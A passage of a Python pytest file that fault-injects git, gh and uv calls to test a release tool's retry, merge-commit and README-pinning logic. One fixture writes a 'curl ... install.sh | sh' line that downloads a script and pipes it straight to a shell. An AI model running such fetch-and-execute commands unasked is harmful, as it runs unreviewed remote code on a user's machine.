                match=["gh", "release", "create", "v0.2.0"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="HTTP 403: Forbidden"
                ),
            ),
        ]
    )

    with pytest.raises(ReleaseError, match="Failed to create release"):
        Phase7GithubRelease(info, "0.2.0", dry_run=False, ops=ops).run()


# --- Phase 8: verify PyPI ---


def _run_phase8(info: ProjectInfo, ops: FaultInjectingOps) -> None:
    """Phase 8 against a project whose release tag exists, as it does in a release."""
    _git(["tag", "v0.1.0"], cwd=str(info.root))
    Phase8VerifyPypi(
        info, "0.1.0", dry_run=False, ops=ops, skips=SkipRecorder(ops=ops)
    ).run()


def test_phase8_verify_pypi_install_timeout_mid_retry_loop(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A hang (not just a failure) at any retry attempt must not be
    swallowed — including an attempt *after* the loop has already retried
    once, not only the very first call.

    Phase 8's 10-attempt retry loop (`uv tool install --force --refresh`)
    only special-cases a non-zero exit; nothing forced a genuine
    `TimeoutExpired` at this call site — distinct from Phase 11's own,
    differently-shaped PyPI resolve check. The loop's own `time.sleep(30)` between
    attempts is real wall-clock the harness has no seam for at the
    `ops.run` level, so `phase08_verify_pypi`'s own `time.sleep` is
    patched to a no-op here — the retry bookkeeping and the second
    attempt still run for real, just without the real 30s wait between
    them. A single-attempt test could not distinguish "nothing catches
    TimeoutExpired" from "nothing catches TimeoutExpired on the first
    attempt specifically".
    """

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr("punt_kit.phases.phase08_verify_pypi.time.sleep", _noop_sleep)

    root = _make_release_project(tmp_path)
    info = detect(root)

    install_cmd = ["uv", "tool", "install", "--force", "--refresh"]
    first_attempt = FaultRule(
        match=install_cmd,
        response=CompletedProcessSpec(returncode=1, stderr="index unreachable"),
    )
    second_attempt = FaultRule(
        match=install_cmd,
        raises=subprocess.TimeoutExpired(install_cmd, 600),
    )
    restore = FaultRule(
        match=["uv", "tool", "install", "--force", "--editable", "."],
        response=CompletedProcessSpec(),
    )
    linked = FaultRule(
        match=["uv", "tool", "dir"],
        response=CompletedProcessSpec(
            stdout=str(uv_receipt(tmp_path / "uv-tools", f'editable = "{root}"'))
        ),
    )
    ops = _fault_ops(rules=[linked, first_attempt, second_attempt, restore])

    with pytest.raises(subprocess.TimeoutExpired):
        _run_phase8(info, ops)

    # Both responses must be consumed: the timeout belongs to the second attempt.
    assert first_attempt.consumed == 1
    assert second_attempt.consumed == 1


def test_phase8_verify_pypi_editable_restore_failure_diagnoses(
    tmp_path: Path,
) -> None:
    """A failing `uv tool install --force --editable .` (restoring the dev
    install after the PyPI verify succeeds) must diagnose, not leak a raw
    CalledProcessError — same external-tool risk class as the install
    retry loop above.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["uv", "tool", "dir"],
                response=CompletedProcessSpec(
                    stdout=str(
                        uv_receipt(tmp_path / "uv-tools", f'editable = "{root}"')
                    )
                ),
            ),
            FaultRule(
                match=["uv", "tool", "install", "--force", "--refresh"],
                response=CompletedProcessSpec(returncode=0),
            ),
            FaultRule(
                match=["uv", "tool", "install", "--force", "--editable", "."],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: no pyproject.toml found"
                ),
            ),
        ]
    )

    with pytest.raises(ReleaseError, match="uv tool install --editable . failed"):
        _run_phase8(info, ops)


def _merge_env(
    root: Path,
    monkeypatch: pytest.MonkeyPatch,
    *,
    pr_number: int = 42,
    url_suffix: str = "",
) -> tuple[FaultInjectingOps, str]:
    """A real git repo on a release branch plus a scripted gh double.

    Wires the ``gh pr list``/``gh pr create``/``gh pr view`` calls every
    ``PrMerger.merge`` invocation needs before it ever reaches the
    squash-merge loop, leaving the caller to add only the merge-loop
    ``FaultRule`` its scenario needs. Also patches ``shutil.which`` so
    these scenarios run on a machine with no real ``gh`` binary installed.
    """
    monkeypatch.setattr("shutil.which", _fake_which_gh)
    branch = "release/v1.0.0"
    _init_git_repo(root)
    # Publish main so post-merge synchronization has a remote branch to fetch.
    _git(["push", "-u", "origin", "main"], cwd=str(root))
    _git(["checkout", "-b", branch], cwd=str(root))
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["gh", "pr", "list"], response=CompletedProcessSpec(stdout="[]")
            ),
            FaultRule(
                match=["gh", "pr", "create"],
                response=CompletedProcessSpec(
                    stdout=(
                        "https://github.com/punt-labs/proj/pull/"
                        f"{pr_number}{url_suffix}\n"
                    )
                ),
            ),
            FaultRule(
                match=["gh", "pr", "view", str(pr_number), "--json", "state"],
                times=None,
                response=CompletedProcessSpec(stdout=json.dumps({"state": "OPEN"})),
            ),
            FaultRule(
                match=[
                    "gh",
                    "pr",
                    "view",
                    str(pr_number),
                    "--json",
                    "mergeCommit",
                    "--jq",
                    ".mergeCommit.oid",
                ],
                times=None,
                response=CompletedProcessSpec(stdout=f"{_MERGE_OID}\n"),
            ),
        ]
    )
    return ops, branch


def test_pr_merge_merge_commit_oid_lookup_failure_diagnoses(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A non-zero `gh pr view --json mergeCommit` (network/auth blip) AFTER
    the squash-merge already landed must diagnose, not leak a raw
    CalledProcessError — same diagnosed-failure convention as every other
    gh/git call in merge(); run_release only catches
    ReleaseError/TimeoutExpired, so an undiagnosed CalledProcessError here
    would escape as a bare traceback.
    """

    def _noop_wait_for_checks(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    def _noop_resolve_threads(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    root = tmp_path / "proj"
    root.mkdir()
    ops, branch = _merge_env(root, monkeypatch)
    ops.append_rule(
        FaultRule(
            match=["gh", "pr", "merge", "42", "--squash", "--delete-branch"],
            response=CompletedProcessSpec(),
        )
    )
    # Inserted at the front: _merge_env's own mergeCommit rule (unlimited
    # `times`) would otherwise be consulted first and never let this one
    # match.
    ops.insert_rule(
        0,
        FaultRule(
            match=[
                "gh",
                "pr",
                "view",
                "42",
                "--json",
                "mergeCommit",
                "--jq",
                ".mergeCommit.oid",
            ],
            response=CompletedProcessSpec(
                returncode=1, stderr="error connecting to api.github.com"
            ),
        ),
    )

    with pytest.raises(ReleaseError, match="resolving its merge commit oid failed"):
        PrMerger(ops=ops).merge(
            cwd=root,
            branch=branch,
            title="chore: release v1.0.0",
            wait_for_checks=_noop_wait_for_checks,
            resolve_threads=_noop_resolve_threads,
        )


def test_pr_merge_merge_commit_oid_null_fails_loud(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """`gh pr view --json mergeCommit --jq .mergeCommit.oid` prints the
    literal string "null" (truthy as a string) when mergeCommit is absent
    from the API response — an empty-stdout check alone misses this case.

    merge() must fail loud instead of returning "null": since merge()
    never returns in that case, Phase 5 (the only consumer of this return
    value) can never receive "null" to hand to `git tag`.
    """

    def _noop_wait_for_checks(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    def _noop_resolve_threads(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    root = tmp_path / "proj"
    root.mkdir()
    ops, branch = _merge_env(root, monkeypatch)
    ops.append_rule(
        FaultRule(
            match=["gh", "pr", "merge", "42", "--squash", "--delete-branch"],
            response=CompletedProcessSpec(),
        )
    )
    ops.insert_rule(
        0,
        FaultRule(
            match=[
                "gh",
                "pr",
                "view",
                "42",
                "--json",
                "mergeCommit",
                "--jq",
                ".mergeCommit.oid",
            ],
            response=CompletedProcessSpec(stdout="null\n"),
        ),
    )

    with pytest.raises(ReleaseError, match="Could not determine the merge commit"):
        PrMerger(ops=ops).merge(
            cwd=root,
            branch=branch,
            title="chore: release v1.0.0",
            wait_for_checks=_noop_wait_for_checks,
            resolve_threads=_noop_resolve_threads,
        )


def test_pr_merge_retries_transient_block_and_succeeds_before_exhaustion(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Retry two transient merge blocks before succeeding on the third attempt."""

    def _noop_sleep(_seconds: float) -> None:
        return None

    def _noop_wait_for_checks(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    monkeypatch.setattr("punt_kit.phases.shared.pr_merge.time.sleep", _noop_sleep)

    root = tmp_path / "proj"
    root.mkdir()
    ops, branch = _merge_env(root, monkeypatch)
    transient = CompletedProcessSpec(
        returncode=1, stderr="required status check has not passed"
    )
    ops.append_rule(
        FaultRule(
            match=["gh", "pr", "merge", "42", "--squash", "--delete-branch"],
            responses=[transient, transient, CompletedProcessSpec()],
        )
    )
    resolve_calls: list[int] = []

    def _record_resolve_threads(_gh: str, _cwd: str, pr: int) -> None:
        resolve_calls.append(pr)

    sha = PrMerger(ops=ops).merge(
        cwd=root,
        branch=branch,
        title="chore: release v1.0.0",
        wait_for_checks=_noop_wait_for_checks,
        resolve_threads=_record_resolve_threads,
    )

    assert sha
    # Once before the merge loop, then once per retry (attempts 1 and 2).
    assert resolve_calls == [42, 42, 42]


def test_pr_merge_retry_exhausts_all_six_attempts_then_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Stop after six transiently blocked attempts and report the failed merge."""

    def _noop_sleep(_seconds: float) -> None:
        return None

    def _noop_wait_for_checks(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    def _noop_resolve_threads(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    monkeypatch.setattr("punt_kit.phases.shared.pr_merge.time.sleep", _noop_sleep)

    root = tmp_path / "proj"
    root.mkdir()
    ops, branch = _merge_env(root, monkeypatch)
    merge_rule = FaultRule(
        match=["gh", "pr", "merge", "42", "--squash", "--delete-branch"],
        response=CompletedProcessSpec(
            returncode=1, stderr="required status check has not passed"
        ),
        times=6,
    )
    ops.append_rule(merge_rule)

    with pytest.raises(ReleaseError, match="Failed to merge PR #42"):
        PrMerger(ops=ops).merge(
            cwd=root,
            branch=branch,
            title="chore: release v1.0.0",
            wait_for_checks=_noop_wait_for_checks,
            resolve_threads=_noop_resolve_threads,
        )

    # Pin the count directly — with only `times=6` + the fixed-transient
    # response, a future off-by-one in the `merge_attempt < 5` guard that
    # gave up after 5 or tried a 7th time would raise the same
    # ReleaseError/message either way (5 attempts: exhausted at the
    # `is_transient` check without a 6th `time.sleep`; 7 attempts: the
    # rule's own exhaustion makes call 7 an unmatched `gh` command, a
    # deny-by-default `AssertionError` instead of `ReleaseError` — so an
    # *unbounded* runaway is already caught, but an off-by-one that stops
    # one attempt early would not be, without this explicit count).
    assert merge_rule.consumed == 6


def test_pr_merge_retry_swallows_a_failed_thread_re_resolve(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A best-effort re-resolve failure mid-retry does not abort the retry.

    Exercises the ``except (ReleaseError, SystemExit,
    subprocess.CalledProcessError)`` swallow: attempt 1 is transiently
    blocked, the subsequent re-resolve raises, and the loop must still
    proceed to attempt 2 instead of propagating that exception.
    """

    def _noop_sleep(_seconds: float) -> None:
        return None

    def _noop_wait_for_checks(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    monkeypatch.setattr("punt_kit.phases.shared.pr_merge.time.sleep", _noop_sleep)

    root = tmp_path / "proj"
    root.mkdir()
    ops, branch = _merge_env(root, monkeypatch)
    ops.append_rule(
        FaultRule(
            match=["gh", "pr", "merge", "42", "--squash", "--delete-branch"],
            responses=[
                CompletedProcessSpec(
                    returncode=1, stderr="required status check has not passed"
                ),
                CompletedProcessSpec(),
            ],
        )
    )
    resolve_calls = 0

    def flaky_resolve_threads(_gh: str, _cwd: str, _pr: int) -> None:
        nonlocal resolve_calls
        resolve_calls += 1
        if resolve_calls == 2:  # the retry's re-resolve, not the first call
            raise ReleaseError("threads API is down")

    sha = PrMerger(ops=ops).merge(
        cwd=root,
        branch=branch,
        title="chore: release v1.0.0",
        wait_for_checks=_noop_wait_for_checks,
        resolve_threads=flaky_resolve_threads,
    )

    assert sha
    printed = capsys.readouterr().out
    assert "Could not re-resolve threads, proceeding with retry" in printed


# --- PrMerger.merge: return value survives a concurrent commit ---


def test_pr_merge_returns_merge_commit_oid_not_a_later_concurrent_commit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """``merge()`` must return the PR's authoritative mergeCommit oid from
    GitHub, not local main HEAD after ``LocalMainSync`` synchronizes it.

    If another commit lands on main between the squash-merge and that
    fetch — a concurrent release, a hotfix — local HEAD becomes the LATER
    commit. The old `git rev-parse --short HEAD` return would have handed
    that back silently instead of the actual merge commit; Phase 5 would
    then tag the wrong commit even with the SHA-threading fix in place,
    since it trusts whatever ``merge()`` returns.
    """

    monkeypatch.setattr("shutil.which", _fake_which_gh)
    root = tmp_path / "proj"
    root.mkdir()
    branch = "release/v1.0.0"
    _init_git_repo(root)
    _git(["push", "-u", "origin", "main"], cwd=str(root))
    _git(["checkout", "-b", branch], cwd=str(root))
    (root / "release.txt").write_text("v1.0.0\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "bump version"], cwd=str(root))

    merge_sha: dict[str, str] = {}

    def fake_run(cmd: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
        if cmd[:3] == ["gh", "pr", "list"]:
            return CompletedProcessSpec(stdout="[]").to_completed_process(cmd)
        if cmd[:3] == ["gh", "pr", "create"]:
            return CompletedProcessSpec(
                stdout="https://github.com/punt-labs/proj/pull/42\n"
            ).to_completed_process(cmd)
        if cmd[:3] == ["gh", "pr", "view"] and "mergeCommit" in cmd:
            return CompletedProcessSpec(
                stdout=f"{merge_sha['oid']}\n"
            ).to_completed_process(cmd)
        if cmd[:3] == ["gh", "pr", "view"]:
            return CompletedProcessSpec(
                stdout=json.dumps({"state": "OPEN"})
            ).to_completed_process(cmd)
        if cmd[:3] == ["gh", "pr", "merge"]:
            # The real squash-merge GitHub performs.
            _git(["checkout", "main"], cwd=str(root))
            _git(["merge", "--squash", branch], cwd=str(root))
            _git(["commit", "-m", "chore: release v1.0.0"], cwd=str(root))
            merge_sha["oid"] = _git_out(["rev-parse", "HEAD"], cwd=str(root))
            # Then, before this process's own sync-back pull runs, a
            # CONCURRENT commit lands on main too — a second release or a
            # hotfix landing independently of this PR.
            _git(["commit", "--allow-empty", "-m", "concurrent release"], cwd=str(root))
            return CompletedProcessSpec().to_completed_process(cmd)
        return cast("Callable[..., subprocess.CompletedProcess[str]]", _run)(
            cmd, **kwargs
        )

    def _noop_wait_for_checks(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    def _noop_resolve_threads(_gh: str, _cwd: str, _pr: int) -> None:
        return None

    ops = _fault_ops(
        real_run=fake_run,
        passthrough=[
            ("gh", "pr", "list"),
            ("gh", "pr", "create"),
            ("gh", "pr", "view"),
            ("gh", "pr", "merge"),
        ],
    )

    sha = PrMerger(ops=ops).merge(
        cwd=root,
        branch=branch,
        title="chore: release v1.0.0",
        wait_for_checks=_noop_wait_for_checks,
        resolve_threads=_noop_resolve_threads,
    )

    concurrent_head = _git_out(["rev-parse", "main"], cwd=str(root))
    assert merge_sha["oid"] != concurrent_head, (
        "test setup bug — the concurrent commit must actually advance main "
        "past the merge commit for this regression to mean anything"
    )
    assert sha == merge_sha["oid"]


# --- PrMerger.merge_in_sibling: secondary cleanup failure -> SkipRecorder ---


def test_merge_in_sibling_secondary_cleanup_failure_reaches_skip_recorder(
    tmp_path: Path,
) -> None:
    """Recap both the primary merge failure and the cleanup checkout failure."""

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)
    (sibling / ".gitkeep").write_text("changed\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="local changes would be overwritten"
                ),
            ),
        ]
    )
    skips = SkipRecorder(ops=ops)

    def failing_merge(**_kwargs: object) -> str:
        raise ReleaseError("required checks never passed")

    merger = PrMerger(ops=ops, skips=skips)
    with pytest.raises(ReleaseError, match="required checks never passed"):
        merger.merge_in_sibling(
            sibling,
            "propagate/v1.0.0",
            [".gitkeep"],
            "chore: propagate v1.0.0",
            "install-all-github",
            dry_run=False,
            merge=failing_merge,
        )

    (notice,) = skips.drain()
    assert "required checks never passed" in notice
    assert "local changes would be overwritten" in notice


def test_merge_in_sibling_solo_cleanup_failure_still_only_infos(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Without a SkipRecorder, report cleanup checkout failure through info only."""

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)
    (sibling / ".gitkeep").write_text("changed\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="local changes would be overwritten"
                ),
            ),
        ]
    )

    def failing_merge(**_kwargs: object) -> str:
        raise ReleaseError("required checks never passed")

    merger = PrMerger(ops=ops)  # no skips= — the _pr_merge/Phase 4 shape
    with pytest.raises(ReleaseError, match="required checks never passed"):
        merger.merge_in_sibling(
            sibling,
            "propagate/v1.0.0",
            [".gitkeep"],
            "chore: propagate v1.0.0",
            "install-all-github",
            dry_run=False,
            merge=failing_merge,
        )

    printed = capsys.readouterr().out
    assert "Warning: could not return sibling install-all-github to main" in printed


def test_merge_in_sibling_cleanup_timeout_does_not_mask_the_primary_failure(
    tmp_path: Path,
) -> None:
    """A hung cleanup checkout must not replace the primary merge failure.

    The cleanup checkout's ``ops.run(..., check=False)`` can still raise
    ``TimeoutExpired`` (a hung git hook) even though ``check=False``
    suppresses non-zero-exit errors. An uncaught ``TimeoutExpired`` inside
    the ``finally`` block would replace the propagating primary exception
    instead of merely accompanying it in the recap.
    """

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)
    (sibling / ".gitkeep").write_text("changed\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                raises=subprocess.TimeoutExpired(
                    cmd=["git", "checkout", "main"], timeout=600
                ),
            ),
        ]
    )
    skips = SkipRecorder(ops=ops)

    def failing_merge(**_kwargs: object) -> str:
        raise ReleaseError("required checks never passed")

    merger = PrMerger(ops=ops, skips=skips)
    # The ORIGINAL exception must propagate, not the cleanup TimeoutExpired.
    with pytest.raises(ReleaseError, match="required checks never passed"):
        merger.merge_in_sibling(
            sibling,
            "propagate/v1.0.0",
            [".gitkeep"],
            "chore: propagate v1.0.0",
            "install-all-github",
            dry_run=False,
            merge=failing_merge,
        )

    (notice,) = skips.drain()
    assert "required checks never passed" in notice
    assert "checkout" in notice


def test_merge_in_sibling_cleanup_timeout_alone_still_propagates(
    tmp_path: Path,
) -> None:
    """A cleanup timeout with no primary failure behaves as it always did.

    When the merge itself succeeds and only the "return to main" cleanup
    hangs, that timeout is the only failure — it must still surface (not
    be swallowed into a quiet info line), matching pre-fix behavior where
    nothing caught this exception at all.
    """

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)
    (sibling / ".gitkeep").write_text("changed\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                raises=subprocess.TimeoutExpired(
                    cmd=["git", "checkout", "main"], timeout=600
                ),
            ),
        ]
    )

    def successful_merge(**_kwargs: object) -> str:
        return "abc1234"

    merger = PrMerger(ops=ops)
    with pytest.raises(subprocess.TimeoutExpired):
        merger.merge_in_sibling(
            sibling,
            "propagate/v1.0.0",
            [".gitkeep"],
            "chore: propagate v1.0.0",
            "install-all-github",
            dry_run=False,
            merge=successful_merge,
        )


def test_merge_in_sibling_branch_lookup_failure_also_reaches_skip_recorder(
    tmp_path: Path,
) -> None:
    """A failed ``git branch --show-current`` is a secondary failure too.

    When the primary merge fails
    AND the cleanup's own branch lookup returns non-zero, ``current``
    becomes ``None`` — that path must record into the ``SkipRecorder``
    recap like the checkout-failure path below it, not fall straight to an
    info-only message.
    """

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)
    (sibling / ".gitkeep").write_text("changed\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "branch", "--show-current"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="fatal: not a git repository"
                ),
            ),
        ]
    )
    skips = SkipRecorder(ops=ops)

    def failing_merge(**_kwargs: object) -> str:
        raise ReleaseError("required checks never passed")

    merger = PrMerger(ops=ops, skips=skips)
    with pytest.raises(ReleaseError, match="required checks never passed"):
        merger.merge_in_sibling(
            sibling,
            "propagate/v1.0.0",
            [".gitkeep"],
            "chore: propagate v1.0.0",
            "install-all-github",
            dry_run=False,
            merge=failing_merge,
        )

    (notice,) = skips.drain()
    assert "required checks never passed" in notice
    assert "could not read current branch" in notice


def test_merge_in_sibling_branch_lookup_failure_alone_still_only_infos(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """No primary exception: a failed branch lookup stays info-only.

    Mirrors ``test_merge_in_sibling_solo_cleanup_failure_still_only_infos``
    for the branch-lookup path specifically — the routing only escalates
    when there is a primary failure for the secondary one to accompany.
    """

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)
    (sibling / ".gitkeep").write_text("changed\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "branch", "--show-current"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="fatal: not a git repository"
                ),
            ),
        ]
    )
    skips = SkipRecorder(ops=ops)

    def successful_merge(**_kwargs: object) -> str:
        return "abc1234"

    merger = PrMerger(ops=ops, skips=skips)
    merger.merge_in_sibling(
        sibling,
        "propagate/v1.0.0",
        [".gitkeep"],
        "chore: propagate v1.0.0",
        "install-all-github",
        dry_run=False,
        merge=successful_merge,
    )

    assert skips.drain() == ()
    printed = capsys.readouterr().out.replace("\n", " ")
    assert "could not read current branch" in printed


def test_merge_in_sibling_status_read_failure_diagnoses(tmp_path: Path) -> None:
    """A failing `git status --porcelain` on the sibling checkout must
    diagnose, not leak a raw CalledProcessError — a cross-repo read, same
    risk class as `SiblingRepo.validate`'s reads and `_sync_profile_readme`'s
    git log, both already diagnosed."""

    sibling = tmp_path / "sibling"
    sibling.mkdir()
    _init_git_repo(sibling)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "status", "--porcelain", "--", ".gitkeep"],
                response=CompletedProcessSpec(
                    returncode=128, stderr="fatal: index file corrupt"
                ),
            )
        ]
    )

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("merge must not run — status read fails first")

    merger = PrMerger(ops=ops)
    with pytest.raises(ReleaseError, match="git status on sibling"):
        merger.merge_in_sibling(
            sibling,
            "propagate/v1.0.0",
            [".gitkeep"],
            "chore: propagate v1.0.0",
            "install-all-github",
            dry_run=False,
            merge=_unreachable_merge,
        )


# --- README SHA pin lands after the release PR's squash-merge ---


def test_phase4_release_pr_pins_readme_after_merge(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Phase 4 lands a second, README-only PR right after the release PR merges."""

    root = tmp_path / "proj"
    root.mkdir()
    (root / "install.sh").write_text(
        "#!/bin/sh\n"
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/proj/"
        "deadbee/install.sh | sh\n"
    )
    (root / "README.md").write_text(
        "# proj\n\n```bash\n"
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/proj/"
        "deadbee/install.sh | sh\n"
        "```\n"
    )

    info = ProjectInfo(root=root, language="python")

    issued: list[list[str]] = []
    pr_number = {"n": 100}
    # Distinguishable per call: `gh pr view --json mergeCommit` runs once
    # after each of the two squash-merges below (the release PR, then the
    # README-pin PR) — giving each a different oid proves
    # _phase4_release_pr returns the FIRST (the release commit), not
    # whatever HEAD became after the second.
    merge_oids = iter(["aaa1111", "bbb2222"])

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        issued.append(list(cmd))
        r = MagicMock()
        r.returncode = 0
        r.stdout = ""
        r.stderr = ""
        if cmd[:2] == ["git", "log"] and "--format=%h" in cmd:
            r.stdout = "1e3a5b7\n"
        elif cmd[:2] == ["git", "log"]:
            r.stdout = ""
        elif cmd[:2] == ["git", "rev-parse"]:
            # Each ref resolves to its own commit: the README's old pin is not
            # the current install.sh commit.
            r.stdout = f"{cmd[2]}-resolved\n"
        elif cmd[:2] == ["git", "status"]:
            r.stdout = " M README.md\n" if cmd[-1] == "README.md" else ""
        elif cmd[:2] == ["git", "branch"] and "--show-current" in cmd:
            r.stdout = "main\n"
        elif cmd[:2] == ["git", "branch"] and "--list" in cmd:
            r.stdout = ""
        elif cmd[:3] == ["gh", "pr", "list"]:
            r.stdout = "[]"
        elif cmd[:3] == ["gh", "pr", "create"]:
            pr_number["n"] += 1
            r.stdout = f"https://github.com/punt-labs/proj/pull/{pr_number['n']}\n"
        elif cmd[:3] == ["gh", "pr", "view"] and "mergeCommit" in cmd:
            r.stdout = f"{next(merge_oids)}\n"
        elif cmd[:3] == ["gh", "pr", "view"]:
            r.stdout = json.dumps({"state": "OPEN"})
        elif cmd[:3] == ["gh", "pr", "merge"]:
            r.returncode = 0
        return r

    def _which_gh(_n: str) -> str:
        return "gh"

    def _no_wait(*_a: object, **_k: object) -> None:
        return None

    def _no_threads(*_a: object, **_k: object) -> None:
        return None

    def _repo_slug(_root: Path) -> str:
        return "punt-labs/proj"

    monkeypatch.setattr(shutil, "which", _which_gh)
    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_wait_for_required_checks", _no_wait)
    monkeypatch.setattr(release, "_resolve_pr_threads", _no_threads)
    monkeypatch.setattr(release, "_get_github_repo", _repo_slug)

    release_sha = release._phase4_release_pr(info, "0.2.0", dry_run=False)  # pyright: ignore[reportPrivateUsage]

    # The squash-merge sha, not whatever HEAD became after the README-pin
    # PR's own squash-merge landed on top of it.
    assert release_sha == "aaa1111"

    pushed_branches = [c[4] for c in issued if c[:3] == ["git", "push", "-u"]]
    assert "release/v0.2.0" in pushed_branches
    assert "release-readme-pin/v0.2.0" in pushed_branches

    created = [c for c in issued if c[:3] == ["gh", "pr", "create"]]
    assert len(created) == 2

    merges = [c for c in issued if c[:3] == ["gh", "pr", "merge"]]
    assert len(merges) == 2

    assert "1e3a5b7" in (root / "README.md").read_text()


def _project_pinned_to_current_install_sha(tmp_path: Path) -> ProjectInfo:
    """A committed project whose README already pins the current install.sh SHA."""
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(
        _readme_with_urls(_pin_url("punt-labs/proj", _current_install_sha(root)))
    )
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "readme pins the current install SHA"], cwd=str(root))
    return detect(root)


def _land_pin_expecting_no_pr(info: ProjectInfo, ops: FaultInjectingOps) -> None:
    """Run ``ReadmeShaPin.land``; a merge means a PR was opened for no change."""

    def _unreachable_merge(**_kwargs: object) -> str:
        raise AssertionError("README already current — no PR may be opened")

    _readme_pin(info, ops).land(
        "0.2.0",
        dry_run=False,
        merge=_unreachable_merge,
        resolve_repo=lambda _root: "punt-labs/proj",
    )


def test_land_readme_sha_pin_noop_when_readme_already_current(
    tmp_path: Path,
) -> None:
    """No PR is created when the README already pins the current install SHA."""
    info = _project_pinned_to_current_install_sha(tmp_path)

    _land_pin_expecting_no_pr(info, _fault_ops())

    root = str(info.root)
    assert _git_out(["branch", "--list", "release-readme-pin/*"], cwd=root) == ""
    assert _git_out(["branch", "--show-current"], cwd=root) == "main"


def test_land_readme_sha_pin_cleanup_diagnoses_checkout_failure(
    tmp_path: Path,
) -> None:
    """A failing `git checkout main` in the no-changes-needed cleanup path
    (README already pins the current SHA) must diagnose, not leak a raw
    CalledProcessError — the same cleanup pattern Phase 9 diagnoses."""
    info = _project_pinned_to_current_install_sha(tmp_path)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: pre-checkout hook rejected"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git checkout main failed"):
        _land_pin_expecting_no_pr(info, ops)


def test_land_readme_sha_pin_cleanup_diagnoses_branch_delete_failure(
    tmp_path: Path,
) -> None:
    """A failing `git branch -D` in the no-changes-needed cleanup path must
    diagnose, not leak a raw CalledProcessError."""
    info = _project_pinned_to_current_install_sha(tmp_path)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "branch", "-D"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: branch is checked out"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git branch -D .* failed"):
        _land_pin_expecting_no_pr(info, ops)


def test_readme_sha_pin_survives_tag(tmp_path: Path) -> None:
    """The README-pinned install.sh SHA is reachable from main after squash-merge.

    Guards against pinning inside the version-bump phase, before the
    squash-merge: that pins a commit that lives only on the release branch,
    which the merge deletes.
    Byte-equality alone would not catch this — a dangling commit still
    resolves via ``git show`` for a while after deletion. Reachability from
    main is the property that matters once CI checks out the release tag.
    """

    root = _make_release_project(tmp_path)
    d = str(root)

    release_branch = "release/v0.2.0"
    _git(["checkout", "-b", release_branch], cwd=d)
    (root / "install.sh").write_text(
        '#!/bin/sh\nPACKAGE="test-pkg"\nVERSION="0.2.0"\n'
        'uv tool install --force "$PACKAGE==$VERSION"\n'
    )
    _git(["add", "install.sh"], cwd=d)
    _git(["commit", "-m", "chore: release v0.2.0"], cwd=d)

    def fake_pr_merge(
        *,
        cwd: Path,
        branch: str,
        title: str,
        body: str = "",
        dry_run: bool = False,
    ) -> str:
        """Simulate `gh pr merge --squash --delete-branch`, entirely locally."""
        r = str(cwd)
        _git(["checkout", "main"], cwd=r)
        _git(["merge", "--squash", branch], cwd=r)
        _git(["commit", "-m", title], cwd=r)
        _git(["branch", "-D", branch], cwd=r)
        return subprocess.run(
            ["git", "rev-parse", "--short", "HEAD"],
            cwd=r,
            capture_output=True,
            text=True,
